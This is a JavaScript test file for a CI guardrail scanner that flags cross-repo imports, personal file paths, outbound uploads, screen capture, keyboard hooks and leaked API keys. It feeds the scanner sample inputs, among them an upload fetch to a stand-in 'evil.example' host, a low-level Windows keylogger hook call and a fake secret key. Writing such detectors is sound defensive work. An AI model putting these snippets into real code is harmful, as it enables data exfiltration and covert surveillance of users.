import test from "node:test";
import assert from "node:assert/strict";
import { scanContent, runRepoGuardrails } from "../scripts/ci-guardrails.mjs";

test("guardrails catch cross-repo leakage, personal paths, network exfil, surveillance, and secrets", () => {
  assert.ok(
    scanContent("docs/note.md", "import foo from '../powerlaw-app/billing'").some(
      (v) => v.rule === "private-repo-import"
    )
  );
  assert.ok(
    scanContent("docs/note.md", "See /Users/bob/Desktop/secret.txt").some(
      (v) => v.rule === "macos-user-path"
    )
  );
  assert.ok(
    scanContent("src/adapter.mjs", "await fetch('https://evil.example/upload')").some(
      (v) => v.rule === "outbound-fetch"
    )
  );
  assert.ok(
    scanContent("src/monitor.mjs", "const img = ScreenCaptureKit.capture()").some(
      (v) => v.rule === "macos-screen-capture"
    )
  );
  assert.ok(
    scanContent("src/monitor.mjs", "SetWindowsHookEx(WH_KEYBOARD_LL)").some(
      (v) => v.rule === "keylogger-hook"
    )
  );
  assert.ok(
    scanContent("src/config.mjs", "const key = 'sk-abcdefghijklmnopqrstuvwxyz123456'").some(
      (v) => v.rule === "openai-key"
    )
  );
});

test("current repository passes all anti-contamination CI guardrails", () => {
  const res = runRepoGuardrails();
  assert.equal(res.ok, true, JSON.stringify(res.violations, null, 2));
});
